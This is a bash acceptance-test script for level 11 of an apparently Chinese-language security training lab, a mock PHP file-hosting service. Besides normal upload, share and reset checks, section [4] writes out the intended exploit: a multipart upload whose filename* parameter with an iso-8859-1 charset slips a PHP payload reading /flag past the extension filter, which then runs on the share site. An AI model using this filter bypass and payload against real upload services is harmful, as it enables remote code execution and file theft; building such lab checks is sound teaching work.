#!/usr/bin/env bash
# 第 11 关验收：正常托管与分享 / 预期链（filename* 字符集分歧）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8111
export LAB_EDGE_PORT="${LAB_EDGE_PORT:-19111}"
EDGE="http://127.0.0.1:${LAB_EDGE_PORT}"

echo "== 第 11 关 · Lantern Cloud 文件托管 =="
lab_down; lab_up; lab_wait /healthz

wait_edge_status() {
  local url="$1" code='000'
  for _ in $(seq 1 40); do
    code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 2 "$url" 2>/dev/null || true)
    [ "$code" = "200" ] && break
    sleep 0.3
  done
  printf '%s' "$code"
}

wait_edge_file() {
  local url="$1" out=''
  for _ in $(seq 1 40); do
    out=$(curl -sS --max-time 2 "$url" 2>/dev/null || true)
    case "$out" in *"$2"*) printf '%s' "$out"; return 0 ;; esac
    sleep 0.3
  done
  printf '%s' "$out"
}

printf '\n[1] 正常业务\n'
page=$(curl -sS "$BASE/")
assert_contains "$page" "文件托管" "概览显示业务名称"
assert_contains "$page" "PHP 8.3" "概览显示站点运行时"
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9Zl1sAAAAASUVORK5CYII=' | base64 -d > "$TMP/photo.png"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -d 'name=品牌素材' "$BASE/api/folders" || true)
assert_contains "$redir" "/files/f-1" "创建文件夹返回详情页"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "folder=f-1" -F "file=@$TMP/photo.png;type=image/png;filename=photo.png" \
  "$BASE/api/upload" || true)
assert_contains "$redir" "/files/f-1?uploaded=1" "合法图片上传成功"
page=$(curl -sS "$BASE/files/f-1")
assert_contains "$page" "photo.png" "文件夹页显示文件名"
assert_contains "$page" "已通过" "文件检查通过"
assert_contains "$page" "image/png" "文件夹页显示声明类型"
curl -sS "$BASE/download/f-1/photo.png" -o "$TMP/download.png" || true
if cmp -s "$TMP/photo.png" "$TMP/download.png"; then ok "托管下载与原始文件一致"; else bad "托管下载与原始文件不一致"; fi
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -X POST "$BASE/api/publish/f-1" || true)
assert_contains "$redir" "/s/s-" "发布后进入分享页"
share="${redir##*/}"
page=$(curl -sS "$BASE/s/$share")
assert_contains "$page" "$EDGE/$share/" "分享页给出站点地址"
assert_eq "$(wait_edge_status "$EDGE/$share/photo.png")" "200" "分享站点正常提供图片"
printf '\n[2] 反例\n'
printf '<?php echo 1; ?>\n' > "$TMP/probe.php"
code=$(curl -sS -o "$TMP/deny.html" -w '%{http_code}' \
  -F "folder=f-1" -F "file=@$TMP/probe.php;type=application/octet-stream;filename=probe.php" \
  "$BASE/api/upload" || true)
assert_eq "$code" "403" "可执行扩展名被拒绝"
assert_contains "$(cat "$TMP/deny.html")" "文件类型不在允许范围内" "拒绝文案为业务提示"
assert_not_contains "$(curl -sS "$BASE/files/f-1")" "probe.php" "被拒绝的文件没有入库"
python3 - "$TMP/star-utf8.bin" <<'PY'
import sys
b = '----lantern11u'
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="folder"\r\n\r\nf-1\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="file"; filename="photo.jpg"; filename*=UTF-8\'\'probe.php\r\n'
    f'Content-Type: image/jpeg\r\n\r\n<?php echo 1; ?>\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
code=$(curl -sS -o /dev/null -w '%{http_code}' -H 'Content-Type: multipart/form-data; boundary=----lantern11u' \
  --data-binary "@$TMP/star-utf8.bin" "$BASE/api/upload" || true)
assert_eq "$code" "403" "UTF-8 扩展名参数同样被拒绝"

printf '\n[3] 无剧透（预期链之前）\n'
lab_spoiler / /files /files/f-1 "/s/$share"

printf '\n[4] 预期链：字符集声明差异 → 入库名变化 → 分享站点执行\n'
python3 - "$TMP/star-iso.bin" <<'PY'
import sys
b = '----lantern11i'
payload = "<?php echo file_get_contents('/flag'); ?>"
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="folder"\r\n\r\nf-1\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="file"; filename="photo.jpg"; filename*=iso-8859-1\'\'probe.php\r\n'
    f'Content-Type: image/jpeg\r\n\r\n{payload}\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -H 'Content-Type: multipart/form-data; boundary=----lantern11i' \
  --data-binary "@$TMP/star-iso.bin" "$BASE/api/upload" || true)
assert_contains "$redir" "/files/f-1?uploaded=1" "带字符集声明的文件被接受"
page=$(curl -sS "$BASE/files/f-1")
assert_contains "$page" "probe.php" "入库文件名按扩展参数解码"
logs=$("${COMPOSE[@]}" logs lantern-11-app 2>/dev/null || true)
assert_contains "$logs" 'filename="photo.jpg"' "入口日志记录声明文件名"
assert_contains "$logs" "note=charset-unsupported" "入口日志记录字符集未被处理"
assert_contains "$logs" "stored name=probe.php" "入库日志记录实际落盘名"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -X POST "$BASE/api/publish/f-1" || true)
share2="${redir##*/}"
out=$(wait_edge_file "$EDGE/$share2/probe.php" "$FLAG")
assert_contains "$out" "$FLAG" "分享站点执行脚本并输出目标内容"
raw=$(curl -sS "$BASE/download/f-1/probe.php")
assert_contains "$raw" "file_get_contents" "托管下载返回原始内容"
assert_not_contains "$raw" "$FLAG" "托管下载不执行脚本"

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz
assert_contains "$(curl -sS "$BASE/files")" "还没有文件夹" "重置后文件夹归零"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -d 'name=重置校验' "$BASE/api/folders" || true)
assert_contains "$redir" "/files/f-1" "重置后创建文件夹仍然成立"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "folder=f-1" -F "file=@$TMP/photo.png;type=image/png;filename=again.png" \
  "$BASE/api/upload" || true)
assert_contains "$redir" "/files/f-1?uploaded=1" "重置后正常上传仍然成立"

lab_finish
